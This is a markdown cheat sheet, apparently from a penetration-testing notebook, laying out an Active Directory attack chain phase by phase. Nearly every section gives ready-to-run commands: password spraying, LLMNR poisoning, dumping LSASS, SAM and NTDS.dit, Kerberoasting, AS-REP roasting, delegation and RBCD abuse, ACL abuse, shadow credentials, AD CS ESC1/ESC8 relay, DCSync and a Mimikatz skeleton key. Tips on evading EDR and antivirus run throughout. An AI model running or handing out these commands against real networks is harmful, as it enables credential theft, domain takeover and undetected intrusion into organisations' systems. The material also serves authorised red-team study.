# 🏢 Active Directory (Core Attacks)
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ AD_HUB]]

> [!TLDR] Mission Control
> This is the heart of the AD attack chain. Move systematically from **Initial Access** → **Credential Access** → **Domain Dominance**. Always document your path, verify prerequisites before running exploits, and be mindful of detection (EDR/SIEM) at every step.

---

## 🚪 Phase 2: Initial Access

> [!CHECK] **Password Spraying**
> - [ ] Test a single, common password against many accounts to find valid credentials without triggering lockouts.
> 
> > [!WARNING] Critical Prerequisite: Check Lockout Policy!
> > Always verify the domain's account lockout threshold first. Spraying 10 passwords against an account with a threshold of 3 **will** lock it out.
> > ```bash
> > nxc smb 10.10.10.10 -u '' -p '' --pass-pol
> > ```
> 
> > [!EXAMPLE] Execution Tools
> > ```bash
> > # NetExec (SMB): Spray one password against many users
> > nxc smb 10.10.10.0/24 -u users.txt -p 'Spring2024!' --continue-on-success --log spray.log
> > 
> > # Kerbrute (Kerberos): Stealthier, avoids SMB event logs entirely
> > kerbrute passwordspray -d corp.local --dc 10.10.10.10 users.txt 'Spring2024!'
> > 
> > # PowerView (PowerShell): Domain password spray from a Windows host
> > Invoke-DomainPasswordSpray -UserList users.txt -Password 'Spring2024!' -Domain corp.local
> > ```

> [!CHECK] **LLMNR / NBT-NS / mDNS Poisoning**
> - [ ] Spoof name resolution requests on the local network to capture NTLMv2 hashes from misconfigured hosts.
> 
> > [!EXAMPLE] Responder (Linux)
> > ```bash
> > sudo responder -I eth0 -wrfvb                # Poisoning mode: spoof and capture NTLMv2 hashes
> > sudo responder -I eth0 -A                    # Analyze mode: listen and report poisoned requests without actively responding (stealthier recon)
> > ```
> 
> > [!EXAMPLE] Inveigh (Windows PowerShell)
> > ```powershell
> > Invoke-Inveigh -NBNS Y -ConsoleOutput Y -FileOutput Y # Native Windows alternative to Responder for hash capturing
> > ```

---

## 🔑 Phase 3: Credential Access & Dumping

> [!CHECK] **Dumping LSASS Memory**
> - [ ] Extract plaintext passwords, NTLM hashes, and Kerberos tickets from the Local Security Authority Subsystem Service.
> 
> > [!DANGER] High Detection Risk
> > LSASS dumping is heavily monitored by EDR. Use stealthy alternatives (nanodump, dumpert) or PPL bypasses if standard Mimikatz is blocked.
> 
> > [!EXAMPLE] Mimikatz (Requires Admin/SYSTEM)
> > ```powershell
> > privilege::debug                             # Enable debug privileges
> > sekurlsa::logonpasswords                     # Extract plaintext, NTLM hashes, and Kerberos tickets
> > sekurlsa::ekeys                              # Extract Kerberos encryption keys (AES128/256, RC4)
> > sekurlsa::minidump lsass.dmp                 # Parse an offline LSASS dump file
> > ```
> 
> > [!SUCCESS] EDR-Evasive Alternatives
> > ```cmd
> > :: ProcDump (Sysinternals - often allow-listed by AV)
> > procdump.exe -accepteula -ma lsass.exe C:\temp\lsass.dmp
> > 
> > :: NetExec Remote Dump (nanodump + pypykatz parsing)
> > nxc smb 10.10.10.10 -u user -p pass -M nanodump --dump-format pypykatz
> > ```

> [!CHECK] **Extracting Local SAM / SYSTEM Hashes**
> - [ ] Dump local account hashes from the registry hives.
> 
> > [!EXAMPLE] Manual Extraction (Requires Admin)
> > ```cmd
> > reg save HKLM\SYSTEM C:\temp\system.hive     # Save SYSTEM hive (required to decrypt SAM)
> > reg save HKLM\SAM C:\temp\sam.hive           # Save SAM hive (contains local user hashes)
> > ```
> > ```bash
> > # Offline Extraction (Attack Machine)
> > secretsdump.py -sam sam.hive -system system.hive LOCAL
> > ```
> 
> > [!EXAMPLE] Remote Extraction (NetExec)
> > ```bash
> > nxc smb 10.10.10.10 -u user -p pass --sam    # Remotely dump SAM and SYSTEM hives
> > ```

> [!CHECK] **Dumping NTDS.dit (Domain Controller)**
> - [ ] Extract the entire Active Directory database to obtain all domain user and computer hashes.
> 
> > [!EXAMPLE] On-DC Extraction Methods (Requires DC Admin)
> > ```cmd
> > :: Method 1: ntdsutil (Creates a full IFM backup)
> > ntdsutil "ac i ntds" "ifm" "create full C:\ntds_backup" q q
> > 
> > :: Method 2: vssadmin (Creates a shadow copy)
> > vssadmin create shadow /for=C:
> > :: Then copy: \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\NTDS\ntds.dit and ...\SYSTEM
> > 
> > :: Method 3: diskshadow (Bypasses some AVs via script execution)
> > diskshadow /s script.txt
> > ```
> 
> > [!EXAMPLE] Offline Parsing (Attack Machine)
> > ```bash
> > secretsdump.py -ntds ntds.dit -system SYSTEM LOCAL -outputfile ntds_extracts.txt
> > ```
> 
> > [!SUCCESS] Stealthiest Method: DRSUAPI (No files written to disk)
> > ```bash
> > nxc smb 10.10.10.10 -u Administrator -p pass --ntds drsuapi
> > ```

> [!CHECK] **Kerberoasting**
> - [ ] Request TGS tickets for accounts with Service Principal Names (SPNs) and crack them offline.
> 
> > [!EXAMPLE] Ticket Request & Cracking
> > ```bash
> > # Impacket: Request and format hashes for Hashcat (Requires valid domain credentials)
> > GetUserSPNs.py -request -dc-ip 10.10.10.10 corp.local/user:pass -outputfile kerb_hashes.txt
> > 
> > # Rubeus: Request SPN tickets and format for Hashcat
> > Rubeus.exe kerberoast /outfile:kerb_hashes.txt /format:hashcat
> > 
> > # NetExec: Identify and extract Kerberoastable users via LDAP
> > nxc ldap 10.10.10.10 -u user -p pass --kerberoasting kerb_hashes.txt
> > 
> > # Hashcat: Crack RC4-HMAC Kerberos TGS tickets (Mode 13100)
> > hashcat -m 13100 kerb_hashes.txt rockyou.txt
> > ```

> [!CHECK] **AS-REP Roasting**
> - [ ] Request authentication data for users with "Do not require Kerberos preauthentication" enabled (no password needed to request!).
> 
> > [!EXAMPLE] Ticket Request & Cracking
> > ```bash
> > # Impacket: No credentials needed if anonymous LDAP is allowed
> > GetNPUsers.py corp.local/ -usersfile users.txt -format hashcat -outputfile asrep_hashes.txt -dc-ip 10.10.10.10
> > 
> > # Rubeus: Roast pre-auth disabled users
> > Rubeus.exe asreproast /format:hashcat /outfile:asrep_hashes.txt /dc:10.10.10.10
> > 
> > # Hashcat: Crack Kerberos 5 AS-REP etype 23 hashes (Mode 18200)
> > hashcat -m 18200 asrep_hashes.txt rockyou.txt
> > ```

> [!CHECK] **GPP & SYSVOL Password Hunting**
> - [ ] Scan the SYSVOL share for legacy Group Policy Preferences (GPP) containing encrypted `cPassword` strings.
> 
> > [!EXAMPLE] NetExec Module
> > ```bash
> > nxc smb 10.10.10.10 -u user -p pass -M gpp_password # Auto-discovers and decrypts GPP cPassword strings
> > ```

---

## 👑 Phase 5.2 & 6: Domain PrivEsc & Dominance

> [!CHECK] **Unconstrained Delegation Abuse**
> - [ ] Coerce a high-value target (like a DC) to authenticate to a compromised host with unconstrained delegation, then steal its cached TGT.
> 
> > [!EXAMPLE] Coercion & Ticket Extraction
> > ```cmd
> > :: 1. Coerce the DC (10.10.10.10) to authenticate to our compromised host (10.10.10.20)
> > SpoolSample.exe 10.10.10.10 10.10.10.20
> > 
> > :: 2. Dump LSASS on the compromised host (10.10.10.20) to extract the DC's cached TGT
> > :: 3. Pass-the-Ticket (PtT) with the extracted TGT to gain Domain Admin access
> > ```

> [!CHECK] **Resource-Based Constrained Delegation (RBCD)**
> - [ ] Abuse write access to a target computer's `msDS-AllowedToActOnBehalfOfOtherIdentity` attribute to impersonate any user to that target.
> 
> > [!EXAMPLE] RBCD Attack Chain
> > ```powershell
> > # 1. Powermad: Create a new attacker-controlled computer account
> > New-MachineAccount -MachineAccount AttackerPC -Password 'Pass123'
> > 
> > # 2. PowerView: Craft a security descriptor and write it to the target's msDS-AllowedToActOnBehalfOfOtherIdentity attribute
> > # (Command omitted for brevity, use Set-DomainObject or similar)
> > 
> > # 3. Rubeus: Perform S4U2Self and S4U2Proxy to impersonate Administrator on the target
> > Rubeus.exe s4u /user:AttackerPC$ /rc4:<AttackerPC_NTLM_Hash> /impersonateuser:Administrator /msdsspn:HOST/TargetComputer /altservice:cifs /ptt
> > ```

> [!CHECK] **Abusing ACLs / DACLs**
> - [ ] Exploit excessive permissions (GenericAll, GenericWrite, WriteDACL, WriteOwner) on privileged objects.
> 
> > [!EXAMPLE] PowerView & Impacket Exploitation
> > ```powershell
> > # GenericAll / WriteProperty: Reset a Domain Admin's password
> > Set-DomainUserPassword -Identity DA_User -Password 'NewPass123!'
> > 
> > # WriteMembers: Add yourself to Domain Admins
> > Add-DomainGroupMember -Identity "Domain Admins" -Members AttackerUser
> > ```
> > ```bash
> > # Impacket dacledit: Add user to group via DACL manipulation from Linux
> > python3 dacledit.py -action write -rights WriteMembers -principal AttackerUser -target "Domain Admins" -dc-ip 10.10.10.10 corp.local/user:pass
> > ```

> [!CHECK] **Shadow Credentials**
> - [ ] Abuse `WriteProperty` on `msDS-KeyCredentialLink` to add a new key credential to a target and authenticate as them via PKINIT.
> 
> > [!EXAMPLE] Certipy + PKINITtools Chain
> > ```bash
> > # 1. Certipy: Add a new key credential to the target and retrieve a TGT (outputs PFX)
> > certipy shadow auto -dc-ip 10.10.10.10 -u user@corp.local -p pass -target TargetComputer$
> > 
> > # 2. PKINITtools: Convert PFX to TGT (ccache)
> > gettgtpkinit.py -pfx-base64 $(cat target.ccache.b64) corp.local/TargetComputer$ out.ccache
> > 
> > # 3. PKINITtools: Extract NTLM hash from the TGT for further PtH attacks
> > getnthash.py -key <AS_REP_key> corp.local/TargetComputer$
> > ```

> [!CHECK] **AD CS Exploitation (ESC1, ESC8)**
> - [ ] Abuse misconfigured Certificate Templates or HTTP Enrollment endpoints to forge high-privilege certificates.
> 
> > [!EXAMPLE] ESC1: Enrollee Supplies Subject
> > ```bash
> > # Request a certificate impersonating the Domain Admin
> > certipy req -ca 'CORP-CA' -template 'VulnerableTemplate' -upn administrator@corp.local -u user@corp.local -p pass
> > ```
> 
> > [!EXAMPLE] ESC8: NTLM Relay to AD CS HTTP Enrollment
> > ```bash
> > # 1. Impacket: Relay coerced NTLM auth (from PetitPotam/PrinterBug) to ADCS to request a DC certificate
> > sudo ntlmrelayx.py -t http://10.10.10.10/certsrv/certfnsh.asp --adcs --template 'DomainController'
> > 
> > # 2. Rubeus: Use the forged certificate to request a TGT
> > Rubeus.exe asktgt /user:administrator@corp.local /certificate:cert.pfx /ptt
> > ```

> [!CHECK] **DCSync**
> - [ ] Mimic a Domain Controller to request password data (hashes) for any user via the DRSUAPI protocol.
> 
> > [!DANGER] Prerequisites
> > Requires `DS-Replication-Get-Changes` and `DS-Replication-Get-Changes-All` rights (e.g., Domain Admins, Account Operators, or custom ACL backdoor).
> 
> > [!EXAMPLE] Execution
> > ```powershell
> > # Mimikatz: Request password data for a specific user
> > lsadump::dcsync /user:corp\Administrator /domain:corp.local
> > ```
> > ```bash
> > # Impacket: Dump all domain hashes (NTDS) remotely via DRSUAPI
> > secretsdump.py corp.local/Administrator:'Pass'@10.10.10.10 -just-dc
> > ```

> [!CHECK] **Skeleton Key**
> - [ ] Inject a master password into LSASS on the DC, allowing authentication as any user with a single, known password.
> 
> > [!DANGER] Extreme Detection Risk
> > Highly intrusive and easily detectable by EDR. Modifies LSASS memory directly. Use only as an absolute last resort in permissive environments.
> 
> > [!EXAMPLE] Mimikatz Execution
> > ```powershell
> > privilege::debug
> > misc::skeleton                                  # Installs the skeleton key. All users can now auth with 'mimikatz' as their password.
> > ```

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ AD_HUB]]  ·  Manual home → [[README]]

